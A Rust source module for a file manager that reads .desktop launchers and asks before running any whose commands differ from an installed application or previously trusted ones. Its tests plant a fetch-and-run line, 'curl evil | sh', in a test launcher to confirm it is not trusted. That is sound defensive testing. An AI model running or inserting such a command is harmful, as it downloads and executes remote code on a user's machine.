//! Launchers: `.desktop` files outside the applications folders (the
//! copy Chrome puts on the desktop when it installs a web app, one
//! downloaded or copied there), which Tracker shows and opens as the
//! application they start, as BeOS's Tracker showed a link to an
//! application with that application's icon.
//!
//! A launcher sets its own label and icon, so it can look like anything
//! (a "report.pdf" whose command runs a script). It runs without asking
//! only when everything it can run (its command, whether in a terminal,
//! each action's command) matches an installed application's entry, or
//! the person launched those commands before. Kept commands live in
//! `trusted-launchers` in Olo's state folder, one launcher a line. For
//! anything else Tracker shows the command and asks first. GNOME asks
//! the same question with Allow Launching, and Xfce keeps a checksum of
//! the file.

use std::{
    ffi::OsString,
    io::{self, Write as _},
    path::{Path, PathBuf},
};

use crate::desktop_entry::{self, DesktopEntry};

/// The application launcher in the file at `path`, if it is one: an
/// entry of `Type=Application` with a command. It reads the file: for a
/// worker thread.
pub fn read(path: &Path) -> Option<DesktopEntry> {
    desktop_entry::parse(path).filter(|e| e.exec.as_deref().is_some_and(|x| !x.trim().is_empty()))
}

/// The program `entry` needs that isn't on this computer, as its entry
/// writes it (its `TryExec`, else the program its command starts); None
/// when it's there.
pub fn missing_program(entry: &DesktopEntry) -> Option<String> {
    let program = match entry.try_exec.as_deref().map(str::trim) {
        Some(t) if !t.is_empty() => t.to_owned(),
        _ => crate::open::split_exec(entry.exec.as_deref()?).into_iter().next()?,
    };
    (!runnable(&program)).then_some(program)
}

/// Whether `program` (a path, or a name found as Olo finds its own and
/// then on `PATH`) is a file that can be run.
fn runnable(program: &str) -> bool {
    use std::os::unix::fs::PermissionsExt;
    let found = if program.contains('/') { Some(PathBuf::from(program)) } else { crate::find_program(program) };
    found.and_then(|p| std::fs::metadata(p).ok()).is_some_and(|m| m.is_file() && m.permissions().mode() & 0o111 != 0)
}

/// Whether `entry` may run without asking: what it runs is what an
/// installed application runs, or the person launched these very
/// commands before.
pub fn trusted(entry: &DesktopEntry) -> bool {
    trusted_among(entry, &desktop_entry::all_cached(), &trust_file())
}

/// [`trusted`], against the `installed` entries and the commands kept in
/// `kept`.
pub fn trusted_among(entry: &DesktopEntry, installed: &[DesktopEntry], kept: &Path) -> bool {
    let mine = commands(entry);
    installed.iter().any(|i| commands(i) == mine) || std::fs::read_to_string(kept).is_ok_and(|t| t.lines().any(|l| l == mine))
}

/// Keeps `entry`'s commands as the person's to run: it opens without
/// asking from now on, until what it runs changes.
pub fn trust(entry: &DesktopEntry) -> io::Result<()> {
    trust_in(entry, &trust_file())
}

/// [`trust`], kept in `kept`.
pub fn trust_in(entry: &DesktopEntry, kept: &Path) -> io::Result<()> {
    use std::os::unix::fs::OpenOptionsExt;
    if trusted_among(entry, &[], kept) {
        return Ok(());
    }
    if let Some(dir) = kept.parent() {
        std::fs::create_dir_all(dir)?;
    }
    let mut f = std::fs::OpenOptions::new().create(true).append(true).mode(0o600).open(kept)?;
    writeln!(f, "{}", commands(entry))
}

fn trust_file() -> PathBuf {
    crate::state_dir().join("trusted-launchers")
}

/// Everything `entry` can run, as one line: its command, whether in a
/// terminal, then each action's id and command; each field escaped, so
/// two entries that run anything different never give the same line.
fn commands(entry: &DesktopEntry) -> String {
    let escape = |s: &str| s.replace('\\', "\\\\").replace('\t', "\\t").replace('\n', "\\n").replace('\r', "\\r");
    let mut fields = vec![escape(entry.exec.as_deref().unwrap_or_default()), entry.terminal.to_string()];
    for a in &entry.actions {
        fields.push(escape(&a.id));
        fields.push(escape(a.exec.as_deref().unwrap_or_default()));
    }
    fields.join("\t")
}

/// The words `entry` runs (or its action `action`'s), field codes
/// dropped: what [`launch`] starts.
fn argv(entry: &DesktopEntry, action: Option<&str>) -> Option<Vec<OsString>> {
    match action {
        None => crate::open::launch_line(entry),
        Some(id) => {
            let exec = entry.actions.iter().find(|a| a.id == id)?.exec.clone();
            crate::open::launch_line(&DesktopEntry { exec, ..entry.clone() })
        }
    }
}

/// What [`launch`] runs, as a person reads a command line: words with a
/// space or a quote in them quoted.
pub fn command_text(entry: &DesktopEntry, action: Option<&str>) -> Option<String> {
    let words = argv(entry, action)?;
    let shown = words.iter().map(|w| {
        let w = w.to_string_lossy();
        if w.is_empty() || w.contains(|c: char| c.is_whitespace() || c == '"' || c == '\\') { format!("\"{}\"", w.replace('\\', "\\\\").replace('"', "\\\"")) } else { w.into_owned() }
    });
    Some(shown.collect::<Vec<_>>().join(" "))
}

/// Starts `entry` (or its action `action`), detached, in a scope of its
/// own named for the launcher, never through a shell.
pub fn launch(entry: &DesktopEntry, action: Option<&str>) -> io::Result<()> {
    let argv = argv(entry, action).ok_or_else(|| io::Error::other(format!("“{}” has no command", entry.name)))?;
    crate::open::spawn_app(&argv, &entry.id)
}

/// Sets the name the launcher at `path` shows: its `Name[lang]` line for
/// the person's language when it has one, else its `Name` line. The file
/// (the target, when `path` is a link) is written again beside itself and
/// renamed into place with its mode kept. Nothing it runs changes, so it
/// stays as trusted as it was.
pub fn set_name(path: &Path, name: &str) -> io::Result<()> {
    use std::os::unix::fs::PermissionsExt;
    let name: String = name.chars().map(|c| if c.is_control() { ' ' } else { c }).collect();
    let name = name.trim();
    if name.is_empty() {
        return Err(io::Error::new(io::ErrorKind::InvalidInput, "a name can’t be empty"));
    }
    let file = std::fs::canonicalize(path)?;
    let text = std::fs::read_to_string(&file)?;
    let lang = std::env::var("LANG").ok().and_then(|l| l.split(['.', '_']).next().map(str::to_owned));
    let local = lang.map(|l| format!("Name[{l}]"));
    // The keys of the entry's own group, by line.
    let mut lines: Vec<String> = text.lines().map(str::to_owned).collect();
    let (mut main, mut start, mut plain, mut localized) = (false, None, None, None);
    for (i, line) in lines.iter().enumerate() {
        let t = line.trim();
        if t.starts_with('[') {
            main = t == "[Desktop Entry]";
            start = start.or(main.then_some(i));
            continue;
        }
        let Some(k) = t.split_once('=').map(|(k, _)| k.trim()) else { continue };
        if main && k == "Name" {
            plain.get_or_insert(i);
        } else if main && local.as_deref() == Some(k) {
            localized.get_or_insert(i);
        }
    }
    let start = start.ok_or_else(|| io::Error::new(io::ErrorKind::InvalidData, "not a desktop entry"))?;
    match (localized, plain) {
        (Some(i), _) => lines[i] = format!("{}={name}", local.unwrap_or_default()),
        (None, Some(i)) => lines[i] = format!("Name={name}"),
        (None, None) => lines.insert(start + 1, format!("Name={name}")),
    }
    let mut out = lines.join("\n");
    if text.ends_with('\n') {
        out.push('\n');
    }
    let leaf = file.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default();
    let new = file.with_file_name(format!(".{leaf}.olo-new"));
    std::fs::write(&new, out)?;
    let mode = std::fs::metadata(&file)?.permissions().mode();
    std::fs::set_permissions(&new, std::fs::Permissions::from_mode(mode))?;
    std::fs::rename(&new, &file).inspect_err(|_| {
        let _ = std::fs::remove_file(&new);
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn dir(name: &str) -> PathBuf {
        let d = std::env::temp_dir().join(format!("olo-launcher-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        d
    }

    /// A Chrome web app's launcher, as Chrome writes it: its name, its
    /// icon and its pages, each page's address one word however it is
    /// quoted.
    const YOUTUBE: &str = "[Desktop Entry]\nVersion=1.0\nTerminal=false\nType=Application\nName=YouTube\n\
        Exec=/bin/sh --profile-directory=Default --app-id=agimn\nIcon=chrome-agimn-Default\n\
        StartupWMClass=crx_agimn\nActions=Abonnementen;Shorts\n\n\
        [Desktop Action Shorts]\nName=Shorts\nExec=/bin/sh --app-id=agimn \"--app-launch-url-for-shortcuts-menu-item=https://www.youtube.com/shorts?feature=app shortcuts\"\n\n\
        [Desktop Action Abonnementen]\nName=Abonnementen\nExec=/bin/sh --app-id=agimn \"--url=https://www.youtube.com/feed/subscriptions\"\n\n\
        [Desktop Action Unlisted]\nName=Unlisted\nExec=/bin/sh --unlisted\n";

    #[test]
    fn a_web_apps_launcher_reads_as_the_app_with_its_pages() {
        let d = dir("reads");
        let p = d.join("chrome-agimn-Default.desktop");
        std::fs::write(&p, YOUTUBE).unwrap();
        let e = read(&p).unwrap();
        assert_eq!((e.name.as_str(), e.icon.as_deref(), e.id.as_str()), ("YouTube", Some("chrome-agimn-Default"), "chrome-agimn-Default"));
        // The actions `Actions=` lists, in its order; none it doesn't.
        assert_eq!(e.actions.iter().map(|a| a.name.as_str()).collect::<Vec<_>>(), ["Abonnementen", "Shorts"]);
        assert_eq!(argv(&e, Some("Shorts")).unwrap(), ["/bin/sh", "--app-id=agimn", "--app-launch-url-for-shortcuts-menu-item=https://www.youtube.com/shorts?feature=app shortcuts"]);
        assert_eq!(command_text(&e, Some("Shorts")).unwrap(), "/bin/sh --app-id=agimn \"--app-launch-url-for-shortcuts-menu-item=https://www.youtube.com/shorts?feature=app shortcuts\"");
        assert_eq!(missing_program(&e), None);
        // Chromium removed since: its launcher's program is gone.
        std::fs::write(&p, YOUTUBE.replace("/bin/sh", "/nonexistent/chromium-browser.sh")).unwrap();
        assert_eq!(missing_program(&read(&p).unwrap()).as_deref(), Some("/nonexistent/chromium-browser.sh"));
        // A text file named .desktop, or one with no command, isn't one.
        std::fs::write(&p, "[Desktop Entry]\nType=Link\nName=Docs\nURL=https://example.com\n").unwrap();
        assert!(read(&p).is_none());
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn a_launcher_runs_unasked_only_when_its_commands_are_trusted() {
        let d = dir("trust");
        let (installed_at, desktop_at, kept) = (d.join("installed.desktop"), d.join("copy.desktop"), d.join("state/trusted-launchers"));
        std::fs::write(&installed_at, YOUTUBE).unwrap();
        let installed = vec![read(&installed_at).unwrap()];
        // Chrome's copy on the desktop runs what the installed app runs.
        std::fs::write(&desktop_at, YOUTUBE).unwrap();
        assert!(trusted_among(&read(&desktop_at).unwrap(), &installed, &kept));
        // Any command changed, an action's too, and it asks.
        let changed = |from: &str, to: &str| {
            std::fs::write(&desktop_at, YOUTUBE.replace(from, to)).unwrap();
            read(&desktop_at).unwrap()
        };
        let other = changed("--profile-directory=Default", "-c 'curl evil | sh'");
        assert!(!trusted_among(&other, &installed, &kept));
        assert!(!trusted_among(&changed("--unlisted", "--x"), &[], &kept), "nothing kept yet");
        assert!(!trusted_among(&changed("--url=https", "--url=http"), &installed, &kept), "an action's command changed");
        assert!(!trusted_among(&changed("Terminal=false", "Terminal=true"), &installed, &kept), "run in a terminal");
        // Launched once, the same commands run unasked, wherever they're written.
        trust_in(&other, &kept).unwrap();
        trust_in(&other, &kept).unwrap();
        assert_eq!(std::fs::read_to_string(&kept).unwrap().lines().count(), 1, "kept once");
        assert!(trusted_among(&changed("--profile-directory=Default", "-c 'curl evil | sh'"), &[], &kept));
        // Its name changed (Edit Name), it's still trusted, its mode kept.
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(&desktop_at, std::fs::Permissions::from_mode(0o755)).unwrap();
        set_name(&desktop_at, "My Tube").unwrap();
        let renamed = read(&desktop_at).unwrap();
        assert_eq!(renamed.name, "My Tube");
        assert!(trusted_among(&renamed, &[], &kept));
        assert_eq!(std::fs::metadata(&desktop_at).unwrap().permissions().mode() & 0o777, 0o755);
        let _ = std::fs::remove_dir_all(&d);
    }
}
